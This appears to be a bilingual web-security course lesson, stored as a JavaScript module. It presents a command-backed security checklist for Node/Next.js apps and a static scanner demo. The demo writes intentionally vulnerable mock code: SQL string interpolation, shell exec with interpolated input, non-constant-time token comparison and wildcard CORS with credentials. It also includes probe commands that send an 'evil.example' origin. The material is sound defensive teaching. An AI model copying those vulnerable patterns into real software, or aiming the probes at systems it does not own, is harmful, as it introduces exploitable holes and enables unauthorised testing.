/**
 * web-security — Chapter 10 — Security review for your project / Chương 10 — Rà soát bảo mật cho dự án của bạn
 * Soạn: Gemini 4 Neon (Antigravity) theo scratchpad agy-a-web-security/BRIEF.md · máy đo kiem.mjs (output đối chiếu lần chạy thật, URL GET 200)
 * · soát kiến thức Claude Sonnet 5.5. Ghép bằng ghep.mjs 2026-12-01T10:49. GIỮ slug + title chương (seeder neo bằng chúng).
 */
export default {
  title: "Chapter 10 — Security review for your project|||Chương 10 — Rà soát bảo mật cho dự án của bạn",
  description: "Tự rà soát đồ án/dự án và trả lời phỏng vấn.",
  lessons: [
    {
      title: "10.1 — A security checklist for Node + Next.js apps|||10.1 — Checklist bảo mật cho ứng dụng Node + Next.js",
      slug: "sec-10-1-checklist",
      type: "LESSON",
      isFreePreview: true,
      description: "Bộ checklist bảo mật 6 tầng cho ứng dụng Node.js và Next.js trong đó mỗi mục đều gắn lệnh kiểm thực thi được, kèm 4 demo chạy thật trên máy và cổng kiểm soát CI bằng node:test.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 10 · Lesson 10.1 · Security review for your project</span>
<h2>A security checklist ticked from memory is theatre — every item needs a verification command</h2>
<p class="lead">Across Chapters 1 through 9, you learned how SQL injection, XSS, IDOR, broken sessions, CORS mistakes, SSRF, leaked secrets, risky dependencies, and blind logging happen and how to fix each one. Yet when a real deadline hits — submitting a capstone project, pushing a new release of your Node + Next.js + nginx stack to a VPS, or opening a Pull Request during an internship — nobody remembers twenty-five security rules off the top of their head. In this lesson, you will build an <strong>executable security checklist</strong> where every item is backed by a concrete command (<code>git grep</code>, <code>curl</code>, <code>npm</code>, <code>docker</code>, and pure Node.js scripts), run four local verification demos on your machine, and wire them into a repeatable pre-release CI gate using Node's built-in <code>node:test</code>.</p>

<h3>1. Why checklists fail when they are just documents — and the pilot's rule</h3>
<p>Think of an airline <strong>pre-flight checklist</strong>. Even a captain with twenty years of flight hours never relies on memory and never ticks a box by saying, <em>"I am pretty sure I set the flaps yesterday."</em> Every line on a cockpit checklist requires checking a physical switch or reading a live gauge — fuel level, hydraulic pressure, warning lights. A software security checklist written in a wiki that asks <em>"Are all routes protected?"</em> without a command to verify it is pure paperwork. An <strong>executable security checklist</strong> turns every question into a gauge: you run a command, and the output proves <code>PASS</code> or <code>FAIL</code> with file names, line numbers, or real HTTP status codes.</p>
<p>Consider a common real-life situation: your team ships a Node + Express + Prisma + Next.js app in Docker behind <code>nginx</code>. On launch day, you checked your login route, added security headers, and verified <code>.env</code> was in <code>.gitignore</code>. Two weeks later, before a demo or sprint review, someone adds a new file-upload route, pastes a third-party API key into <code>NEXT_PUBLIC_*</code> so a UI widget works quickly, or adds a new <code>location</code> block in <code>nginx</code>. <strong>What if you never re-run a command-backed checklist after those edits?</strong> The app keeps compiling, feature tests stay green, and a fresh vulnerability silently ships to production.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Static code &amp; secret grep</span><span class="lz-d">Scan source files, <code>.env*</code>, and <code>.gitignore</code> for dangerous sinks (<code>&#36;queryRawUnsafe</code>, <code>dangerouslySetInnerHTML</code>, <code>exec</code>, <code>NEXT_PUBLIC_</code> secrets, <code>===</code> on tokens).</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Dependencies &amp; build config</span><span class="lz-d">Check lockfile integrity, <code>npm audit</code> advisories, <code>next.config</code> hardening, and non-root <code>Dockerfile</code> hygiene.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Runtime HTTP &amp; AuthZ probes</span><span class="lz-d">Send live requests against a local or staging server to prove headers, cookie flags, CORS rejection, IDOR <code>403</code>, mass-assignment blocks, and session revocation.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Edge &amp; ops verification</span><span class="lz-d">Verify the real <code>nginx</code>/HTTPS layer, body-size limits, redacted JSON logs, and backup restore readiness.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Automate as a CI gate</span><span class="lz-d">Move repeatable checks into <code>npm run security:check</code> and <code>node:test</code> so any future Pull Request that breaks an invariant fails automatically.</span></div>
</div>

<div class="note-ct"><strong>Lessons from real student production incidents:</strong> In a real student web project running in production, four separate findings show exactly why command-backed checklists beat human memory: (1) a comment claimed dangerous upload types were <em>"rejected on every upload path,"</em> yet two newer presigned-URL routes signed client-supplied <code>ContentType</code> directly without calling <code>assertSafeUploadType</code>, and the completion endpoint accepted another user's object key — proving that a comment can never replace grepping every call site; (2) changing a password incremented <code>roleVersion</code> in the database, but no REST authentication middleware or refresh endpoint actually checked <code>roleVersion</code>, leaving stolen tokens usable and refreshable for up to 30 days — a single runtime check (change password, then replay the old token expecting <code>401</code>) catches this immediately; (3) a third-party key placed in <code>NEXT_PUBLIC_GIPHY_API_KEY</code> was baked into the browser bundle at build time until moved behind a backend proxy route; and (4) an internal <code>/role</code> route compared <code>X-Internal-Token</code> using <code>===</code> instead of <code>timingSafeEqual</code> — a pattern caught in one second by a static grep rule.</div>

<h3>2. The attacker's angle: four real incidents an executable checklist would have caught</h3>
<p>Attackers do not hunt for exotic zero-days when simple configuration slips, unpatched frameworks, or missing route checks are sitting in plain sight. Four documented breaches illustrate what happens when checklist items are skipped or only checked manually:</p>
<ul>
<li><strong>Equifax (2017 — <code>CVE-2017-5638</code>, Apache Struts):</strong> A patch for the critical Apache Struts vulnerability was available months before the breach, yet an internet-facing dispute portal remained unpatched. U.S. congressional and GAO investigations reported that an internal scan missed the vulnerable application path and an expired TLS certificate blinded traffic inspection. <em>Checklist takeaway:</em> dependency and patch checks must run across <strong>every</strong> deployed service and container, not just one main repo.</li>
<li><strong>Capital One (2019 — SSRF + misconfigured WAF and IAM):</strong> According to U.S. Department of Justice filings, an attacker exploited a misconfigured web application firewall (WAF) to send server-side requests to the AWS instance metadata endpoint (<code>169.254.169.254</code>) and retrieve temporary credentials with overly broad S3 permissions. <em>Checklist takeaway:</em> verifying outbound URL restrictions (SSRF, <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>) and least-privilege cloud/database credentials belongs directly in your pre-release checklist.</li>
<li><strong>Uber (2016 — credentials stored in a private GitHub repository):</strong> As disclosed by Uber in 2017 and documented in FTC/DOJ proceedings, attackers gained access to a private GitHub repository containing cloud storage credentials and downloaded sensitive user and driver data. <em>Checklist takeaway:</em> "our repo is private" is not a security boundary — secret scanning over code and Git history (<a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Lesson 7.2</a>) must run automatically.</li>
<li><strong>Next.js Middleware Authorization Bypass (March 2025 — <code>CVE-2025-29927</code>, <code>GHSA-f82v-jwr5-mffw</code>):</strong> A critical vulnerability in Next.js allowed an attacker sending a crafted <code>x-middleware-subrequest</code> header to skip <code>middleware.ts</code> execution on vulnerable versions. Any application that enforced authentication or admin access <em>only</em> inside <code>middleware.ts</code> — without re-checking the session inside API Route Handlers or Server Actions — was exposed. <em>Checklist takeaway:</em> a Next.js checklist must verify <strong>both</strong> patched framework versions (<strong>A03:2025 Software Supply Chain Failures</strong>) and in-handler authorisation (<strong>A01:2025 Broken Access Control</strong>).</li>
</ul>

<h3>3. The complete 6-layer Node + Next.js security checklist (every item with a command)</h3>
<p>Before running individual scripts, look at where every security control lives in a typical Node + Next.js + PostgreSQL + Redis + <code>nginx</code> + Docker deployment. Checking only one layer leaves gaps in the others:</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Layer 1 · Input &amp; XSS (Ch 1–2)</span><span class="lz-v">SQL/NoSQL parameterisation, safe <code>child_process</code>, no unsanitised HTML/Markdown, no <code>javascript:</code> URLs. Maps to <strong>A05:2025 Injection</strong> (formerly A03:2021).</span></div>
<div class="lz-layer"><span class="lz-k">Layer 2 · Auth &amp; Access Control (Ch 3–4)</span><span class="lz-v">Per-record ownership (IDOR), server-side RBAC, mass-assignment allow-lists, strong password hashing, cookie flags, session revocation. Maps to <strong>A01:2025 Broken Access Control</strong> &amp; <strong>A07:2025 Authentication Failures</strong>.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 3 · Browser, Headers &amp; Next.js (Ch 2, 5)</span><span class="lz-v">CSP, <code>nosniff</code>, framing guard, HSTS, strict CORS allow-list, CSRF / <code>SameSite</code>, <code>next.config</code> &amp; Server Action auth. Maps to <strong>A02:2025 Security Misconfiguration</strong>.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 4 · Server-Side &amp; Errors (Ch 6)</span><span class="lz-v">SSRF allow-list, safe upload content-type &amp; ownership, JSON body size limits, ReDoS hygiene, generic error responses. Maps to <strong>A01:2025</strong> &amp; <strong>A10:2025 Mishandling of Exceptional Conditions</strong>.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 5 · Secrets, Deps &amp; Docker (Ch 7–8)</span><span class="lz-v">No secrets in Git or <code>NEXT_PUBLIC_*</code>, <code>timingSafeEqual</code>, lockfile + <code>npm audit</code>, non-root Docker container, <code>.dockerignore</code>. Maps to <strong>A03:2025 Supply Chain</strong> &amp; <strong>A04:2025 Cryptographic Failures</strong>.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 6 · Logs, Alerts &amp; Backups (Ch 9)</span><span class="lz-v">Structured JSON logs with <code>requestId</code>, zero secrets in logs, 401/403 spike detection, tested database restore. Maps to <strong>A09:2025 Security Logging and Alerting Failures</strong>.</span></div>
</div>

<p>New to Next.js? Three terms appear throughout this checklist: a <strong>Server Action</strong> (marked with <code>"use server"</code>) is a function that runs on the server and is called by the browser like a public <code>POST</code> endpoint — so it must verify auth and ownership itself; <code>middleware.ts</code> is Next.js's perimeter file that runs before matched requests reach routes; and <code>images.remotePatterns</code> is the allow-list of external image hosts Next.js is allowed to fetch and proxy on the server side.</p>

<p>Use the master table below as your working reference. Every single row pairs a concrete risk with the exact command to verify it and the expected pass signal:</p>

<table>
<thead>
<tr><th>ID &amp; Check item</th><th>Verification command (Mac / Linux / Git Bash)</th><th>PASS signal</th><th>Deep-dive lesson</th></tr>
</thead>
<tbody>
<tr><td><strong>L1-1</strong> No raw SQL string concatenation</td><td><code>git grep -nE '&#92;&#36;(queryRawUnsafe|executeRawUnsafe)|&#92;.query&#92;(&#96;[^&#96;]*&#92;&#36;&#92;{' src/</code></td><td>Zero matches (exit code 1 from <code>git grep</code>; single quotes prevent shell expansion)</td><td><a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">1.1 SQLi</a></td></tr>
<tr><td><strong>L1-2</strong> No shell injection or unchecked path join</td><td><code>git grep -nE 'child_process|exec&#92;(|execSync&#92;(|eval&#92;(|new Function' src/</code></td><td>Zero raw <code>exec()</code> with user input; only audited <code>execFile()</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">1.3 Command</a></td></tr>
<tr><td><strong>L1-3</strong> No unsanitised HTML sink in React/Next.js</td><td><code>git grep -n "dangerouslySetInnerHTML" app/ src/</code></td><td>Every match wraps input in <code>DOMPurify.sanitize()</code> or <code>sanitizeHtml()</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">2.2 React XSS</a></td></tr>
<tr><td><strong>L2-1</strong> Ownership check on object routes (IDOR)</td><td><code>curl -s -o /dev/null -w "%{http_code}&#92;n" -H "Authorization: Bearer &#36;USER_A_TOKEN" http://127.0.0.1:3000/api/orders/USER_B_ID</code></td><td>Returns <code>403</code> (or <code>404</code>), never <code>200</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">3.1 IDOR</a></td></tr>
<tr><td><strong>L2-2</strong> Mass assignment blocked on update routes</td><td><code>curl -s -X PATCH -H "Authorization: Bearer &#36;USER_A_TOKEN" -H "Content-Type: application/json" -d '{"displayName":"Test","role":"admin"}' http://127.0.0.1:3000/api/profile</code></td><td>Returned <code>role</code> stays <code>student</code>/<code>user</code>, never <code>admin</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">3.3 Mass assign</a></td></tr>
<tr><td><strong>L2-3</strong> Server Actions &amp; Route Handlers verify auth directly</td><td><code>git grep -l "use server" app/ src/ | xargs -r git grep -LE "requireSession|getServerSession|verifyAuth"</code></td><td>Zero files missing an explicit auth call (use <code>-r</code> on GNU/modern BSD so empty input does not scan the whole repo; on older macOS check non-empty input first or use Demo 3 <code>OPS-02</code>; also audit each inline function-level <code>"use server"</code>)</td><td><a href="/courses/web-security/learn?lessonSlug=sec-3-2-vai-tro">3.2 RBAC</a></td></tr>
<tr><td><strong>L2-4</strong> Session cookie hardened</td><td><code>curl -sI -X POST -H "Content-Type: application/json" -d '{"email":"...","password":"..."}' https://staging.example/api/login | grep -i "^set-cookie:"</code></td><td>Includes <code>HttpOnly</code>, <code>Secure</code> (HTTPS), <code>SameSite=Lax</code> or <code>Strict</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">4.2 Sessions</a></td></tr>
<tr><td><strong>L2-5</strong> Old tokens revoked after password change</td><td>Change password via API, then replay old token against <code>GET /api/me</code> and <code>POST /api/auth/refresh</code></td><td>Both return <code>401</code> (e.g., <code>SESSION_REVOKED</code>)</td><td><a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">4.3 JWT</a></td></tr>
<tr><td><strong>L2-6</strong> Login brute-force rate limit active</td><td><code>for i in $(seq 1 20); do curl -s -o /dev/null -w "%{http_code} " -X POST -H "Content-Type: application/json" -d '{"email":"a@b.c","password":"wrong"}' http://127.0.0.1:3000/api/login; done</code></td><td>Returns <code>429</code> (Too Many Requests) after the threshold (e.g., 5–10 attempts), never unlimited <code>401</code>s</td><td><a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">4.4 Brute force</a></td></tr>
<tr><td><strong>L3-1</strong> Security headers present &amp; fingerprint hidden</td><td><code>curl -sI https://staging.example/ | grep -iE "content-security-policy|x-content-type-options|x-frame-options|strict-transport-security|referrer-policy|x-powered-by"</code></td><td>Has CSP, <code>nosniff</code>, HSTS, framing guard; <strong>no</strong> <code>X-Powered-By</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">5.4 Headers</a></td></tr>
<tr><td><strong>L3-2</strong> CORS rejects untrusted origins with credentials</td><td><code>curl -sI -H "Origin: https://evil.example" http://127.0.0.1:3000/api/me | grep -i "access-control-allow"</code></td><td>No reflection of <code>https://evil.example</code> with <code>Allow-Credentials: true</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">5.2 CORS</a></td></tr>
<tr><td><strong>L3-3</strong> Next.js <code>images.remotePatterns</code> &amp; <code>poweredByHeader</code></td><td><code>git grep -nE "poweredByHeader|remotePatterns|hostname" next.config.*</code></td><td><code>poweredByHeader: false</code> set; no wildcard <code>hostname: "**"</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">6.1 SSRF</a></td></tr>
<tr><td><strong>L3-4</strong> CSRF protection &amp; <code>SameSite</code> on cookie-auth mutations</td><td><code>curl -s -o /dev/null -w "%{http_code}&#92;n" -X POST -H "Cookie: sid=VALID_SID" -H "Origin: https://evil.example" http://127.0.0.1:3000/api/profile</code></td><td>Rejected with <code>403</code> (untrusted <code>Origin</code> / missing CSRF token) AND session cookie sets <code>SameSite=Lax</code> or <code>Strict</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">5.1 CSRF</a></td></tr>
<tr><td><strong>L4-1</strong> Upload paths share one safe content-type &amp; owner guard</td><td><code>git grep -nE "presign|PutObjectCommand|multer" src/</code></td><td>Every upload/presign path passes through one central type/size/owner check</td><td><a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">6.2 Uploads</a></td></tr>
<tr><td><strong>L4-2</strong> Body size limit &amp; safe 500 error responses</td><td>Send oversized JSON (&gt; limit) and trigger a handled error route</td><td>Returns <code>413</code> for huge payload; <code>500</code> hides stack traces &amp; DB URLs</td><td><a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">6.4 DoS</a></td></tr>
<tr><td><strong>L5-1</strong> No secrets in <code>NEXT_PUBLIC_*</code> or built JS chunks</td><td><code>git grep -nE "NEXT_PUBLIC_[A-Z0-9_]*(SECRET|KEY|TOKEN|PASSWORD|DATABASE)" .</code> and scan <code>.next/static/</code></td><td>Zero secrets in client env vars or compiled browser bundles</td><td><a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">7.4 Frontend</a></td></tr>
<tr><td><strong>L5-2</strong> No <code>.env</code> tracked &amp; secret scan clean</td><td><code>git ls-files ".env*"</code>, <code>git check-ignore -v .env</code>, and <code>gitleaks detect --source . --no-banner</code></td><td>Only <code>.env.example</code> tracked; <code>.env</code> ignored by Git; zero real secrets detected</td><td><a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">7.2 Git secrets</a></td></tr>
<tr><td><strong>L5-3</strong> Constant-time token/HMAC comparison</td><td><code>git grep -nE "===.*(TOKEN|SECRET|SIGNATURE)|timingSafeEqual" src/</code></td><td>All secret/HMAC checks use <code>crypto.timingSafeEqual</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">4.3 JWT</a></td></tr>
<tr><td><strong>L5-4</strong> Dependencies audited &amp; lockfile pinned</td><td><code>npm audit --omit=dev --audit-level=high</code> and check <code>package-lock.json</code> committed</td><td>Zero unresolved critical/high runtime advisories; lockfile present</td><td><a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">8.1 npm audit</a></td></tr>
<tr><td><strong>L5-5</strong> Docker runs non-root &amp; excludes <code>.env</code></td><td><code>docker run --rm --entrypoint id my-app:latest</code> and inspect <code>.dockerignore</code></td><td><code>uid</code> ≠ 0 (not <code>root</code>, e.g., <code>uid=1000(node)</code>); <code>.dockerignore</code> excludes <code>.env</code> and <code>.git</code></td><td><a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">7.3 Docker/CI</a></td></tr>
<tr><td><strong>L6-1</strong> Logs redact secrets &amp; include <code>requestId</code></td><td>Trigger a failed login and inspect app/nginx logs with <code>grep -iE "password|authorization|bearer"</code></td><td>Zero plaintext passwords or Bearer tokens in logs; <code>requestId</code> present</td><td><a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">9.1 Logging</a></td></tr>
<tr><td><strong>L6-2</strong> Alerts fire &amp; backup restores cleanly</td><td>Send a burst of 401/403 in staging; test <code>pg_restore</code> into a scratch DB</td><td>Alert notification arrives; backup restores with zero errors</td><td><a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">9.4 Backups</a></td></tr>
</tbody>
</table>

<p>To run a fast five-minute manual sweep against your own Node + Next.js repository and staging server, you can keep a copy-paste shell cheat sheet like this (illustrative — not executed in this lesson; Demos 1–4 below run equivalent checks live in pure Node.js):</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Static code &amp; secret checks inside your git repository</span>
git ls-files ".env*"
git grep -nE 'NEXT_PUBLIC_[A-Z0-9_]*(SECRET|KEY|TOKEN|PASSWORD|DATABASE)' .
git grep -nE '&#92;&#36;queryRawUnsafe|dangerouslySetInnerHTML|exec&#92;(' src/ app/

<span class="tok-comment"># 2. Supply-chain &amp; lockfile checks</span>
npm ci --ignore-scripts --dry-run
npm audit --omit=dev --audit-level=high

<span class="tok-comment"># 3. Live HTTP header &amp; CORS checks against staging/local URL</span>
curl -sI https://staging.example/ | grep -iE "strict-transport|content-security|x-content-type|x-frame|x-powered-by"
curl -sI -H "Origin: https://evil.example" https://staging.example/api/me | grep -i "access-control"

<span class="tok-comment"># 4. Docker non-root &amp; image secret check</span>
docker run --rm --entrypoint id my-app:latest
docker history --no-trunc my-app:latest | grep -iE "SECRET|TOKEN|PASSWORD"</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Trap — trusting Next.js <code>middleware.ts</code> as your only security gate.</strong> Many developers put <code>if (!hasCookie) return NextResponse.redirect('/login')</code> inside <code>middleware.ts</code> and stop checking authentication inside their Server Actions or <code>app/api/**/route.ts</code> handlers. First, redirects in middleware are a <em>UX convenience</em>, not object-level authorisation — middleware usually does not know whether user A owns booking #1002. Second, vulnerabilities like <code>CVE-2025-29927</code> (March 2025) proved that relying on a single perimeter middleware can fail catastrophically if that layer is ever bypassed. Always follow <strong>defence in depth</strong>: keep <code>middleware.ts</code> for fast redirects, AND enforce authentication plus ownership inside every Route Handler, Server Action, and Data Access Layer function.</p></div>

<h3>4. Hands-on Step 1: Running a static code &amp; secret checklist on a repo</h3>
<p>Shell <code>git grep</code> commands are great for quick ad-hoc checks, yet writing your static checklist as a small Node.js script (<code>scripts/security-check.mjs</code>) has two huge advantages: it runs identically on macOS, Linux, and Windows (no GNU vs BSD <code>grep</code> flag differences), and it prints clear <code>PASS</code>/<code>FAIL</code> lines with OWASP references and fix hints.</p>

<div class="callout warn"><strong>Ethics &amp; safety rule for all demos in this lesson:</strong> Every demo script in this lesson operates strictly on temporary mock directories in your OS temp folder or temporary HTTP servers bound to <code>127.0.0.1</code> (loopback) that close immediately in <code>finally</code>. Never run automated probes or fuzzers against websites, APIs, or university/company systems you do not own or hold explicit written permission to test.</div>

<p>Quick JavaScript note before reading Demo 1: <code>fs.mkdtempSync(...)</code> creates an isolated temporary folder so the demo leaves zero junk in your workspace; <code>fs.readdirSync(dir, { withFileTypes: true })</code> lets us check <code>entry.isDirectory()</code> without extra system calls; and inside <code>CHK-02</code>, the regex negative lookahead <code>(?!&#92;s*(?:DOMPurify&#92;.sanitize|sanitizeHtml))</code> means "match <code>__html:</code> ONLY when it is NOT immediately followed by a call to <code>DOMPurify.sanitize</code> or <code>sanitizeHtml</code>."</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-1-checklist/01-static-code-checklist.mjs</span>
<span class="tok-comment">// Executable static security checklist for a Node + Next.js codebase.</span>
<span class="tok-comment">// Creates a temporary demo workspace (vulnerable vs hardened) and cleans up on exit.</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const RULES = [
  {
    id: 'CHK-01',
    name: 'No secrets in NEXT_PUBLIC_* env vars',
    owasp: 'A02:2025 / A04:2025',
    filePattern: /&#92;.(env|env&#92;.example|ts|tsx|js|mjs)$/,
    regex: /NEXT_PUBLIC_[A-Z0-9_]*(SECRET|KEY|TOKEN|PASSWORD|PRIVATE|DATABASE_URL)/,
    hint: 'Move secret calls behind a server-side API route proxy; keep only truly public values in NEXT_PUBLIC_*.',
  },
  {
    id: 'CHK-02',
    name: 'No unsanitized dangerouslySetInnerHTML',
    owasp: 'A05:2025 (Injection/XSS)',
    filePattern: /&#92;.(tsx|jsx)$/,
    regex: /dangerouslySetInnerHTML&#92;s*=&#92;s*&#92;{&#92;{&#92;s*__html:(?!&#92;s*(?:DOMPurify&#92;.sanitize|sanitizeHtml))/,
    hint: 'Render plain text via JSX or sanitize HTML with DOMPurify/sanitize-html before passing to __html.',
  },
  {
    id: 'CHK-03',
    name: 'No interpolated raw SQL queries',
    owasp: 'A05:2025 (SQLi)',
    filePattern: /&#92;.(ts|js|mjs)$/,
    regex: /(&#92;$queryRawUnsafe|&#92;bquery&#92;(&#92;s*&#96;[^&#96;]*&#92;$&#92;{|&#92;bexecute&#92;(&#92;s*&#96;[^&#96;]*&#92;$&#92;{)/,
    hint: 'Use Prisma parameterized queries ($queryRaw tagged template) or placeholders ($1, ?).',
  },
  {
    id: 'CHK-04',
    name: 'No shell exec() with interpolated input',
    owasp: 'A05:2025 (Command Injection)',
    filePattern: /&#92;.(ts|js|mjs)$/,
    regex: /&#92;bexec&#92;(&#92;s*&#96;[^&#96;]*&#92;$&#92;{/,
    hint: 'Use execFile() with an argument array and allow-listed inputs instead of a shell string.',
  },
  {
    id: 'CHK-05',
    name: 'No === comparison for secret/internal tokens',
    owasp: 'A04:2025 / A07:2025',
    filePattern: /&#92;.(ts|js|mjs)$/,
    regex: /(internalToken|apiKey|webhookSecret|x-internal-token)[^&#92;n]*===|===[^&#92;n]*(INTERNAL_TOKEN|API_SECRET|WEBHOOK_SECRET)/i,
    hint: 'Compare secrets with crypto.timingSafeEqual() after checking byte lengths.',
  },
  {
    id: 'CHK-06',
    name: 'No wildcard CORS paired with credentials',
    owasp: 'A02:2025 (Security Misconfiguration)',
    filePattern: /&#92;.(ts|js|mjs)$/,
    regex: /origin:&#92;s*['"]&#92;*['"][&#92;s&#92;S]{0,120}credentials:&#92;s*true|credentials:&#92;s*true[&#92;s&#92;S]{0,120}origin:&#92;s*['"]&#92;*['"]/,
    hint: 'Use an explicit origin allow-list when credentials: true is enabled.',
  },
  {
    id: 'CHK-07',
    name: '.gitignore excludes .env files',
    owasp: 'A02:2025 / A04:2025',
    customCheck(rootDir) {
      const giPath = path.join(rootDir, '.gitignore');
      if (!fs.existsSync(giPath)) return [{ file: '.gitignore', line: 0, snippet: 'Missing .gitignore file' }];
      const content = fs.readFileSync(giPath, 'utf8');
      const hasEnvIgnore = /^(&#92;.env(&#92;.&#92;*|&#92;*)?|&#92;*&#92;.env)$/m.test(content);
      return hasEnvIgnore ? [] : [{ file: '.gitignore', line: 1, snippet: '.env pattern not found in .gitignore' }];
    },
    hint: 'Add .env and .env.* (except .env.example) to .gitignore before first commit.',
  },
];

function walkFiles(dir, baseDir = dir) {
  const results = [];
  for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
    if (entry.name === 'node_modules' || entry.name === '.git') continue;
    const full = path.join(dir, entry.name);
    if (entry.isDirectory()) {
      results.push(...walkFiles(full, baseDir));
    } else {
      results.push({ full, rel: path.relative(baseDir, full) });
    }
  }
  return results;
}

function runStaticChecklist(rootDir) {
  const files = walkFiles(rootDir);
  let passed = 0;
  for (const rule of RULES) {
    const findings = [];
    if (rule.customCheck) {
      findings.push(...rule.customCheck(rootDir));
    } else {
      for (const f of files) {
        if (!rule.filePattern.test(f.rel)) continue;
        const content = fs.readFileSync(f.full, 'utf8');
        const match = rule.regex.exec(content);
        if (match) {
          const line = content.slice(0, match.index).split('&#92;n').length;
          const lineText = content.split('&#92;n')[line - 1].trim();
          findings.push({ file: f.rel, line, snippet: lineText });
        }
      }
    }
    if (findings.length === 0) {
      passed++;
      console.log(&#96;[PASS] &#36;{rule.id} &#36;{rule.name}&#96;);
    } else {
      console.log(&#96;[FAIL] &#36;{rule.id} &#36;{rule.name} (&#36;{rule.owasp})&#96;);
      for (const item of findings) {
        console.log(&#96;       -&gt; &#36;{item.file}:&#36;{item.line} | &#36;{item.snippet}&#96;);
      }
      console.log(&#96;       Fix: &#36;{rule.hint}&#96;);
    }
  }
  console.log(&#96;Summary: &#36;{passed}/&#36;{RULES.length} checks passed.&#96;);
  return passed === RULES.length;
}

function writeTree(baseDir, tree) {
  for (const [rel, content] of Object.entries(tree)) {
    const full = path.join(baseDir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content, 'utf8');
  }
}

const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-10-1-static-'));
try {
  const vulnDir = path.join(tmpRoot, 'labflow-vulnerable');
  writeTree(vulnDir, {
    '.gitignore': 'node_modules/&#92;n.next/&#92;n',
    '.env.example': 'NEXT_PUBLIC_GIPHY_API_KEY=demo-key&#92;nDATABASE_URL=postgres://...&#92;n',
    'web/components/BioCard.tsx': 'export function BioCard({ html }: { html: string }) {&#92;n  return &lt;div dangerouslySetInnerHTML={{ __html: html }} /&gt;;&#92;n}&#92;n',
    'api/src/routes/search.ts': 'export async function findUser(prisma: any, email: string) {&#92;n  return prisma.$queryRawUnsafe(&#96;SELECT id, email FROM users WHERE email = &#92;'&#36;{email}&#92;'&#96;);&#92;n}&#92;n',
    'api/src/routes/export.ts': 'import { exec } from "node:child_process";&#92;nexport function runExport(name: string) {&#92;n  return exec(&#96;tar -czf /tmp/&#36;{name}.tar.gz ./exports&#96;);&#92;n}&#92;n',
    'api/src/routes/role.ts': 'export function isInternal(headerVal: string) {&#92;n  return headerVal === process.env.INTERNAL_TOKEN;&#92;n}&#92;n',
    'api/src/app.ts': 'export const corsOptions = { origin: "*", credentials: true };&#92;n',
  });

  const safeDir = path.join(tmpRoot, 'labflow-hardened');
  writeTree(safeDir, {
    '.gitignore': 'node_modules/&#92;n.next/&#92;n.env&#92;n.env.local&#92;n',
    '.env.example': 'NEXT_PUBLIC_APP_NAME=LabFlow&#92;nGIPHY_API_KEY=server-only-runtime-secret&#92;n',
    'web/components/BioCard.tsx': 'import DOMPurify from "isomorphic-dompurify";&#92;nexport function BioCard({ html }: { html: string }) {&#92;n  return &lt;div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html) }} /&gt;;&#92;n}&#92;n',
    'api/src/routes/search.ts': 'export async function findUser(prisma: any, email: string) {&#92;n  return prisma.$queryRaw&#96;SELECT id, email FROM users WHERE email = &#36;{email}&#96;;&#92;n}&#92;n',
    'api/src/routes/export.ts': 'import { execFile } from "node:child_process";&#92;nexport function runExport(safeId: string) {&#92;n  return execFile("tar", ["-czf", &#96;/tmp/&#36;{safeId}.tar.gz&#96;, "./exports"]);&#92;n}&#92;n',
    'api/src/routes/role.ts': 'import crypto from "node:crypto";&#92;nexport function isInternal(headerVal: string, expected: string) {&#92;n  const a = Buffer.from(headerVal);&#92;n  const b = Buffer.from(expected);&#92;n  return a.length === b.length &amp;&amp; crypto.timingSafeEqual(a, b);&#92;n}&#92;n',
    'api/src/app.ts': 'export const corsOptions = { origin: ["https://app.example.local"], credentials: true };&#92;n',
  });

  console.log('=== SCAN 1: Vulnerable Node + Next.js repo ===');
  runStaticChecklist(vulnDir);

  console.log('&#92;n=== SCAN 2: Hardened Node + Next.js repo ===');
  runStaticChecklist(safeDir);
} finally {
  fs.rmSync(tmpRoot, { recursive: true, force: true });
}</code></pre>

